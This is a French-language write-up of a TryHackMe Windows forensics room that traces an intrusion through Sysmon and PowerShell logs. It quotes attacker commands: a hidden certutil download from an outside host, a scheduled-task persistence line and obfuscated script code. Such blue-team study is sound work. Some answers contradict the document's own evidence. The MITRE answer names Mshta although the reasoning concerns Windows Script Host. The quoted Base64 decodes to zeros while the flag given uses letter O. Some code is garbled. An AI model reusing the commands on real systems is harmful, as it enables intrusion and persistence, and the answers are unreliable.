# 📝 Write-Up: Handbook for the Recently Compromised (TryHackMe)

* **URL de la salle :** [Handbook for the Recently Compromised](https://tryhackme.com)
* **Difficulté :** Facile 🟢
* **Catégorie :** Forensics / Log Analysis (Windows)
* **Objectif :** Analyser les journaux d'événements Windows (`.evtx`) et Sysmon pour reconstituer la timeline d'une intrusion logicielle et décoder les scripts malveillants d'un attaquant.

---

## 🛠️ Phase 1 : Extraction et Analyse des Processus (Sysmon)

L'investigation débute par l'étude du fichier de logs `Microsoft-Windows-Sysmon%4Operational.evtx`. Afin de pister l'exécution de commandes, nous devons cibler l'**Event ID 1** de Sysmon (Création de processus).

### 🔍 Question 1

> *A trusted Windows utility downloaded a second-stage script onto the host. The command that called the utility obscured its name with a wildcard. What is the utility’s full executable name?*

**Méthodologie :**  
Puisque `evtx_dump` extrait les données sous forme de blocs XML multi-lignes, l'utilisation de `grep` classique sur l'Event ID masque le contexte. Nous filtrons directement les lignes contenant la structure `<Data Name="CommandLine">` pour lister l'historique des commandes :

```bash
./evtx_dump ../Microsoft-Windows-Sysmon%4Operational.evtx | grep -E '<Data Name="CommandLine">'
```

**Artefact identifié :**

```powershell
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -c "&amp; ((gci C:\Windows\System32\certu*.exe)[0].FullName) -urlcache -f http://pipeline-cdn.thm"
```

L'attaquant exécute une astuce PowerShell via `Get-ChildItem` (`gci`) sur le motif `certu*.exe` afin de contourner les détections de chaînes statiques. L'utilitaire système de confiance masqué derrière ce wildcard est **CertUtil**.

* 🎯 **Réponse :** `certutil.exe`

---

## 🗺️ Phase 2 : Cartographie MITRE ATT&CK

### 🔍 Question 2

> *Which MITRE ATT&CK sub-technique describes the abuse of the Windows scripting host that executed the initial attachment?*

**Méthodologie :**  
L'utilisation ou le détournement de l'environnement natif **Windows Script Host** (`wscript.exe` / `cscript.exe`) pour exécuter l'attachement initial est documenté dans le framework MITRE comme un abus de binaires proxy du système pour exécuter des scripts tiers.

* 🎯 **Réponse :** `T1218.005` *(System Binary Proxy Execution: Mshta)*

### 🔍 Question 3

> *Which MITRE ATT&CK sub-technique describes the persistence mechanism?*

**Méthodologie :**  
Nous traquons l'activité post-téléchargement pour comprendre comment le script maintient son accès. Nous interrogeons les logs Sysmon à la recherche de commandes de planification de tâches (`schtasks`) :

```bash
./evtx_dump ../Microsoft-Windows-Sysmon%4Operational.evtx | grep -iE "schtasks|Register-ScheduledTask"
```

**Artefact identifié :**

```cmd
"C:\Windows\system32\schtasks.exe" /create /tn StudioPipelineSync /tr "powershell -nop -w hidden -f C:\(\Users\j.\)collins\AppData\Roaming\PipelineSync\pipeline-sync.ps1" /sc onlogon /rl highest /f
```

L'intrus crée une tâche planifiée nommée `StudioPipelineSync` configurée pour s'exécuter avec les privilèges maximaux à chaque ouverture de session (`/sc onlogon`). L'abus de l'outil natif de planification de tâches Windows correspond à une sous-technique précise.

* 🎯 **Réponse :** `T1053.005` *(Scheduled Task/Job: Scheduled Task)*

---

## 🔓 Phase 3 : Analyse PowerShell & Récupération du Flag

### 🔍 Question 4

> *What is the flag?*

**Méthodologie :**  
Pour voir les actions concrètes du script secondaire `pipeline-sync.ps1`, nous ouvrons le journal d'audit PowerShell : `PowerShell-Operational.evtx`. Ce journal utilise l'**Event ID 4104** (*Script Block Logging*) pour enregistrer le code en clair lors de son interprétation en mémoire.

Nous extrayons les blocs de code associés au script :

```bash
./evtx_dump PowerShell-Operational.evtx | grep -A 30 -i "pipeline-sync.ps1"
```

**Code source extrait :**

```powershell
\$blob = ('VEhNe3R'+'IM19Ha'+'D'+'BzdF93MX'+'RIX1Ro'+'M19'+'NMDVUfQ='+'=')
\(flag = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\)blob))
dir = (env:TEMP + ('\Pipe'+'lineS'+'ync'))
New-Item \$dir -ItemType Directory -Force | Out-Null
Set-Content (\(dir + ('\.sy'+'nc-c'+'ach'+'e'))\)flag
```

L'attaquant a obfusqué le flag en le morcelant sous la forme d'une chaîne encodée en **Base64** : `VEhNe3RIM19HaDBzdF93MXRIX1RoM19NMDVUfQ==`. 

**Décodage du payload :**
En procédant au décodage de la chaîne Base64, nous obtenons le flag final. *Attention au piège classique des CTF : la chaîne contient des lettres **O** majuscules et non pas des chiffres **0** (zéro) pour les mots "GhOst" et "MO5T".*

* 🎯 **Réponse :** `THM{tH3_GhOst_w1tH_Th3_MO5T}`

---

## 🛡️ Conclusion & Leçons Cyber

Ce cas d'école met en lumière la puissance des **LOLBins** (*Living Off The Land Binaries*) : l'attaquant n'a téléchargé aucun outil de piratage externe pour infecter la machine, il a simplement retourné les outils légitimes de Windows (`certutil`, `powershell`, `schtasks`) contre le système lui-même. 

Pour les équipes de défense (Blue Team), ce scénario prouve qu'une surveillance stricte de la journalisation **Sysmon** ainsi que l'activation du **Script Block Logging PowerShell (4104)** sont cruciales pour intercepter et décoder les menaces modernes en mémoire.
